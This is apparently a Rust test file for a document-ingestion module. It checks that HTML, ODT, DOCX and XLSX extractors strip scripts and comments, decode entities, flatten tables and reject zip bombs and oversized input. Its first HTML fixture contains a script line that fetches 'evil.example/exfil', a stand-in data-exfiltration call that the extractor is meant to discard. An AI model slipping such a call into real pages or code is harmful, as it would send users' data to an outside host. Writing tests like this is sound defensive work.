use std::io::{Cursor, Write};

use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

use super::super::extract_html::extract_html;
use super::super::extract_odt::extract_odt;
use super::super::extract_pdf_docx::extract_docx;
use super::super::extract_tables_chunk::{chunk_extracted_blocks, extract_spreadsheet};
use super::super::*;
use super::build_odt_bytes;

#[test]
fn html_extractor_strips_scripts_decodes_entities_and_extracts_tables() {
    let html = br#"<!DOCTYPE html>
<html>
<head>
  <title>ClaraOS &amp; Dreadnought</title>
  <style>.hidden { display: none; } /* </script> */</style>
  <script type="text/javascript">
    const secret = "SHOULD_NOT_APPEAR";
    if (1 < 2 && 3 > 1) { fetch("https://evil.example/exfil"); }
  </script>
</head>
<body>
  <noscript>NOSCRIPT_SHOULD_NOT_APPEAR</noscript>
  <!-- <p>COMMENT_SHOULD_NOT_APPEAR</p> -->
  <h1>Architecture &mdash; Overview</h1>
  <p>Clara runs with 100&#37; local storage &amp; &#x201C;zero&#x201D; network fetches. R&D rocks&nbsp;!</p>
  <table>
    <tr><th>Component</th><th>Budget</th></tr>
    <tr><td>VRAM</td><td>16 GB &copy;</td></tr>
  </table>
</body>
</html>"#;

    let blocks = extract_html(html, 64 * 1024).expect("HTML extraction should succeed");
    let joined = blocks
        .iter()
        .map(|b| b.text.as_str())
        .collect::<Vec<_>>()
        .join("\n");

    assert!(!joined.contains("SHOULD_NOT_APPEAR"));
    assert!(!joined.contains("NOSCRIPT_SHOULD_NOT_APPEAR"));
    assert!(!joined.contains("COMMENT_SHOULD_NOT_APPEAR"));
    assert!(!joined.contains("display: none"));
    assert!(joined.contains("ClaraOS & Dreadnought"));
    assert!(joined.contains("Architecture \u{2014} Overview"));
    assert!(joined.contains("100% local storage & \u{201C}zero\u{201D} network fetches. R&D rocks !"));
    assert!(joined.contains("Component: VRAM | Budget: 16 GB \u{00A9}"));

    assert!(blocks.iter().any(|b| matches!(
        &b.locator,
        DocumentLocator::HtmlSection { heading: Some(h), element, .. }
        if h.contains("Architecture") && element == "h1"
    )));
    assert!(blocks.iter().any(|b| matches!(
        &b.locator,
        DocumentLocator::HtmlSection { element, .. }
        if element == "table:row_1"
    )));

    // Enforce max_extracted_bytes
    let err = extract_html(html, 20).unwrap_err();
    assert_eq!(err.0, IngestionStatus::Oversized);
}

#[test]
fn odt_extractor_reads_headings_paragraphs_tables_and_rejects_zip_bombs() {
    let content_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"
  xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"
  xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">
  <office:body>
    <office:text>
      <text:h text:outline-level="1">Memory Architecture</text:h>
      <text:p>Clara uses <text:span>four</text:span><text:s text:c="1"/>memory layers &amp; SQLite.</text:p>
      <table:table table:name="Specs">
        <table:table-row>
          <table:table-cell><text:p>Layer</text:p></table:table-cell>
          <table:table-cell><text:p>Role</text:p></table:table-cell>
        </table:table-row>
        <table:table-row>
          <table:table-cell><text:p>Current</text:p></table:table-cell>
          <table:table-cell><text:p>Active turn</text:p></table:table-cell>
        </table:table-row>
      </table:table>
    </office:text>
  </office:body>
</office:document-content>"#;

    let odt = build_odt_bytes(content_xml, CompressionMethod::Deflated);
    let blocks = extract_odt(&odt, 64 * 1024).expect("ODT extraction should succeed");
    assert_eq!(blocks.len(), 4);
    assert_eq!(blocks[0].text, "Memory Architecture");
    assert!(matches!(
        &blocks[0].locator,
        DocumentLocator::OdtParagraph { heading: Some(h), paragraph_index: 0, table_cell: None }
        if h == "Memory Architecture"
    ));
    assert_eq!(blocks[1].text, "Clara uses four memory layers & SQLite.");
    assert_eq!(blocks[3].text, "Layer: Current | Role: Active turn");
    assert!(matches!(
        &blocks[3].locator,
        DocumentLocator::OdtParagraph { table_cell: Some(c), .. }
        if c == "row_1"
    ));

    // Zip-bomb / decompression ratio guard (> 100:1 over 32 KiB)
    let padding = " ".repeat(200 * 1024);
    let bomb_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"
  xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">
  <office:body><office:text><text:p>{padding}</text:p></office:text></office:body>
</office:document-content>"#
    );
    let bomb_odt = build_odt_bytes(&bomb_xml, CompressionMethod::Deflated);
    let err = extract_odt(&bomb_odt, 64 * 1024 * 1024).unwrap_err();
    assert_eq!(err.0, IngestionStatus::Oversized);
    assert!(err.1.contains("zip-bomb"));

    // Enforce max_extracted_bytes on normal ODT
    let small_err = extract_odt(&odt, 20).unwrap_err();
    assert_eq!(small_err.0, IngestionStatus::Oversized);

    // Missing content.xml rejected as EncryptedOrCorrupt
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut cursor);
        zw.start_file("mimetype", SimpleFileOptions::default()).unwrap();
        zw.write_all(b"application/vnd.oasis.opendocument.text")
            .unwrap();
        zw.finish().unwrap();
    }
    let corrupt_err = extract_odt(&cursor.into_inner(), 64 * 1024).unwrap_err();
    assert_eq!(corrupt_err.0, IngestionStatus::EncryptedOrCorrupt);
}

#[test]
fn odt_extractor_preserves_enclosing_paragraph_around_nested_paragraphs() {
    let content_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"
  xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">
  <office:body>
    <office:text>
      <text:p>Outer start<text:note><text:note-body><text:p>Footnote body</text:p></text:note-body></text:note> outer end.</text:p>
    </office:text>
  </office:body>
</office:document-content>"#;
    let odt = build_odt_bytes(content_xml, CompressionMethod::Deflated);
    let blocks = extract_odt(&odt, 64 * 1024).expect("nested ODT extraction should succeed");
    assert_eq!(blocks.len(), 2);
    assert_eq!(blocks[0].text, "Footnote body");
    assert_eq!(blocks[1].text, "Outer start outer end.");
}

#[test]
fn html_extractor_flushes_unclosed_headings_and_paragraphs_before_blocks_and_tables() {
    let html = br#"<html><body>
<h1>Open Heading
<p>First para
<table><tr><th>Col</th></tr><tr><td>Val</td></tr></table>
</body></html>"#;
    let blocks = extract_html(html, 64 * 1024).expect("HTML extraction should succeed");
    let texts: Vec<&str> = blocks.iter().map(|b| b.text.as_str()).collect();
    assert_eq!(texts, vec!["Open Heading", "First para", "Col", "Col: Val"]);
    assert!(matches!(
        &blocks[1].locator,
        DocumentLocator::HtmlSection { heading: Some(h), element, .. }
        if h == "Open Heading" && element == "p"
    ));
}

#[test]
fn docx_and_xlsx_zip_bomb_limits_and_unclosed_tr_and_chunk_locators() {
    // 1. Zip bomb guard rejects oversized decompressed entry in DOCX/XLSX before parsing.
    let bomb_payload = "A".repeat(128 * 1024);
    let mut zip_buf = Cursor::new(Vec::new());
    {
        let mut zw = ZipWriter::new(&mut zip_buf);
        let opts =
            SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
        zw.start_file("word/document.xml", opts).unwrap();
        std::io::Write::write_all(&mut zw, bomb_payload.as_bytes()).unwrap();
        zw.finish().unwrap();
    }
    let zip_bytes = zip_buf.into_inner();
    let (st_docx, _) = extract_docx(&zip_bytes, 64 * 1024).unwrap_err();
    assert_eq!(st_docx, IngestionStatus::Oversized);
    let (st_xlsx, _) = extract_spreadsheet(&zip_bytes, 64 * 1024).unwrap_err();
    assert_eq!(st_xlsx, IngestionStatus::Oversized);

    // 2. HTML unclosed <tr> is flushed before next <tr>.
    let html = br#"<html><body><table><tr><th>Key</th><tr><td>k1</td></table></body></html>"#;
    let blocks = extract_html(html, 64 * 1024).unwrap();
    let texts: Vec<&str> = blocks.iter().map(|b| b.text.as_str()).collect();
    assert_eq!(texts, vec!["Key", "Key: k1"]);

    // 3. chunk_extracted_blocks computes distinct TextRange sub-locators.
    let src_text = "alpha line\n\nbeta line\n\ngamma line\n";
    let chunks = chunk_extracted_blocks(
        SupportedFormat::Txt,
        &[ExtractedBlock {
            text: src_text.to_string(),
            locator: DocumentLocator::TextRange {
                line_start: 1,
                line_end: 5,
                byte_start: 0,
                byte_end: src_text.len(),
            },
        }],
        16,
    );
    assert!(chunks.len() >= 2);
    assert_ne!(chunks[0].1, chunks[1].1);
    match (&chunks[0].1, &chunks[1].1) {
        (
            DocumentLocator::TextRange {
                line_start: ls0,
                byte_start: bs0,
                ..
            },
            DocumentLocator::TextRange {
                line_start: ls1,
                byte_start: bs1,
                ..
            },
        ) => {
            assert_eq!(*ls0, 1);
            assert!(*ls1 > *ls0);
            assert!(*bs1 > *bs0);
        }
        other => panic!("expected TextRange locators, got {other:?}"),
    }
}
